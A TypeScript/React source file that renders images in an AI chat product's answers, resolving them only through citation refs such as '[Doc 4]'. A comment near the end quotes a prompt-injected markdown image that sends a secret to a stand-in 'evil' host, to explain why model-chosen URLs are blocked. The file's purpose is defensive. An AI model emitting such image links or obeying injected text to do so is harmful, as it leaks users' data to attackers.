import * as React from 'react';
import { useOptionalCitationViewer } from '../citation-viewer';
import type { ResolvedProps } from './registry';

/**
 * Images in an answer are never addressed by URL. The model names a source it
 * was given (`ref="[Doc 4]"`) and the conversation resolves it through the
 * message's citations, so only images that reached the model can be shown.
 */

export type ImageSource = {
  src: string;
  /** Where clicking the image leads; the full-size image. */
  href: string;
  alt: string;
  /** Document figures (plans, charts) are shown whole; photos may be cropped. */
  fit: 'contain' | 'cover';
};

/**
 * Resolves a ref to an image: `'pending'` while the message's citations have
 * not arrived yet, null when the ref names no image.
 */
export type ImageResolver = (ref: string) => ImageSource | null | 'pending';

/** Without a conversation (tests, previews) no ref resolves. */
export const ImageResolverContext = React.createContext<ImageResolver>(
  () => null,
);

/** `Doc 4`, `[Doc 4]` or `[doc 4]` as the canonical `[Doc 4]`. */
export function normalizeImageRef(ref: unknown): string | null {
  if (typeof ref !== 'string') return null;
  const match = ref.trim().match(/^\[?\s*doc\s*(\d+)\s*\]?$/i);
  return match ? `[Doc ${match[1]}]` : null;
}

export type ImageUrlBuilders = {
  /** A picture extracted from an uploaded document. */
  documentImage: (citation: any) => string | null;
  /** A cited web page's preview picture, served through the API. */
  webImage: (citation: any) => string | null;
};

/**
 * Resolver over a message's citations. `citations` is undefined while the
 * answer streams. Document image citations resolve to the extracted picture,
 * web citations with a stored preview picture to that picture, and a connected
 * tool's stored picture to that copy.
 */
export function createImageResolver(
  citations: any[] | undefined,
  urls: ImageUrlBuilders,
): ImageResolver {
  return (ref) => {
    const refId = normalizeImageRef(ref);
    if (!refId) return null;
    if (!citations) return 'pending';
    const citation = citations.find(
      (item) =>
        typeof item?.display_ref === 'string' &&
        item.display_ref.toLowerCase() === refId.toLowerCase(),
    );
    if (!citation) return null;

    if (citation.content_type === 'image') {
      const src = urls.documentImage(citation);
      if (!src) return null;
      const pages = Array.isArray(citation.page_numbers)
        ? citation.page_numbers
        : [];
      const name =
        citation.document_name ?? citation.source ?? citation.file_name ?? '';
      return {
        src,
        href: src,
        alt: [name, pages.length ? `p. ${pages[0]}` : '']
          .filter(Boolean)
          .join(', '),
        fit: 'contain',
      };
    }

    if (
      citation.source_provider === 'tool_image' &&
      typeof citation.image_storage_key === 'string' &&
      citation.image_storage_key
    ) {
      // A connected tool's picture (a logo): yeos keeps a copy, because the
      // tool's link may expire, so the copy is also what a click opens.
      const src = urls.webImage(citation);
      if (!src) return null;
      return {
        src,
        href: src,
        alt: typeof citation.source === 'string' ? citation.source : '',
        fit: 'contain',
      };
    }

    const pageUrl =
      typeof citation.source_url === 'string' &&
      /^https?:\/\//i.test(citation.source_url)
        ? citation.source_url
        : null;
    if (
      pageUrl &&
      typeof citation.image_url === 'string' &&
      citation.image_url.startsWith('https://')
    ) {
      const src = urls.webImage(citation);
      if (!src) return null;
      return {
        src,
        // A page's preview picture leads to the page itself.
        href: pageUrl,
        alt: typeof citation.source === 'string' ? citation.source : '',
        fit: 'cover',
      };
    }
    return null;
  };
}

// The picture is a block in a flex frame: an inline image sits on the text
// baseline and leaves a gap under it, so it looked too high in its frame.
/**
 * Opens a picture yeos serves (a document's figure, a tool's stored picture)
 * in the conversation's image viewer; a web page's preview picture leads to
 * its page instead, and outside a conversation the link opens as usual.
 */
function useOpenInViewer(
  source: ImageSource | null | 'pending',
  name: string,
): ((event: React.MouseEvent<HTMLAnchorElement>) => void) | undefined {
  const viewer = useOptionalCitationViewer();
  if (
    !viewer ||
    !source ||
    source === 'pending' ||
    source.href !== source.src
  ) {
    return undefined;
  }
  return (event) => {
    // A modified click still opens the picture in a new tab.
    if (
      event.metaKey ||
      event.ctrlKey ||
      event.shiftKey ||
      event.button !== 0
    ) {
      return;
    }
    event.preventDefault();
    viewer.open({
      kind: 'image',
      fileUrl: source.src,
      fileName: name,
      pages: [],
    });
  };
}

const THUMBNAIL_CLASSES =
  'relative flex aspect-[5/4] w-24 shrink-0 items-center justify-center overflow-hidden rounded-lg bg-muted sm:w-32';
const FIGURE_FRAME_CLASSES =
  'relative flex items-center justify-center overflow-hidden rounded-lg border border-border/60 bg-muted/40';

/**
 * A cited image: a fixed-size thumbnail at the start of a row, or a figure
 * with an optional caption on its own. Refs that do not resolve, and images
 * that fail to load, render nothing.
 */
export function ImageBlock({
  props,
  inRow,
  inline,
}: {
  props: ResolvedProps;
  inRow: boolean;
  inline: (text: string) => React.ReactNode;
}) {
  const resolve = React.useContext(ImageResolverContext);
  const [failed, setFailed] = React.useState(false);
  const source = typeof props.ref === 'string' ? resolve(props.ref) : null;
  const caption =
    typeof props.caption === 'string' && props.caption ? props.caption : null;
  const openInViewer = useOpenInViewer(
    source,
    source && source !== 'pending' ? source.alt : '',
  );

  if (source === null || failed) return null;

  if (source === 'pending') {
    return (
      <div
        aria-hidden
        data-testid="image-pending"
        className={
          inRow
            ? `${THUMBNAIL_CLASSES} animate-pulse`
            : `${FIGURE_FRAME_CLASSES} h-48 w-full animate-pulse`
        }
      />
    );
  }

  const image = (
    <a
      href={source.href}
      target="_blank"
      rel="noopener noreferrer"
      onClick={openInViewer}
      className={`${inRow ? THUMBNAIL_CLASSES : FIGURE_FRAME_CLASSES}${openInViewer ? ' cursor-zoom-in' : ''}`}
    >
      <img
        src={source.src}
        alt={caption ?? source.alt}
        loading="lazy"
        onError={() => setFailed(true)}
        className={
          inRow
            ? // A whole picture (a logo, a plan) keeps a margin to the frame.
              `block size-full ${source.fit === 'cover' ? 'object-cover' : 'object-contain p-2'}`
            : 'block max-h-80 w-auto max-w-full object-contain'
        }
      />
    </a>
  );

  if (inRow) return image;
  return (
    <figure className="m-0 flex min-w-0 flex-col gap-1.5">
      {image}
      {caption ? (
        <figcaption className="text-xs text-muted-foreground">
          {inline(caption)}
        </figcaption>
      ) : null}
    </figure>
  );
}

/** The ref a Markdown image names in place of a URL, e.g. `![Plan](Doc4)`. */
function markdownImageRef(src: unknown): string | null {
  if (typeof src !== 'string') return null;
  try {
    return normalizeImageRef(decodeURIComponent(src));
  } catch {
    return null;
  }
}

/**
 * A Markdown image in an answer. Model output must never make the browser
 * load a URL it chose (a prompt-injected `![](https://evil/?d=secret)` would
 * leak data on render), so only a cited image, named by its ref, is shown,
 * and it loads from yeos. Every other image renders nothing.
 */
export function MarkdownImage({ src, alt }: { src?: unknown; alt?: unknown }) {
  const resolve = React.useContext(ImageResolverContext);
  const [failed, setFailed] = React.useState(false);
  const ref = markdownImageRef(src);
  const source = ref ? resolve(ref) : null;
  const openInViewer = useOpenInViewer(
    source,
    source && source !== 'pending'
      ? source.alt || (typeof alt === 'string' ? alt : '')
      : '',
  );
  if (source === null || source === 'pending' || failed) return null;
  return (
    <a
      href={source.href}
      target="_blank"
      rel="noopener noreferrer"
      onClick={openInViewer}
      className={`inline-block max-w-full${openInViewer ? ' cursor-zoom-in' : ''}`}
    >
      <img
        src={source.src}
        alt={typeof alt === 'string' && alt ? alt : source.alt}
        loading="lazy"
        onError={() => setFailed(true)}
        className="max-h-80 w-auto max-w-full rounded-lg object-contain"
      />
    </a>
  );
}
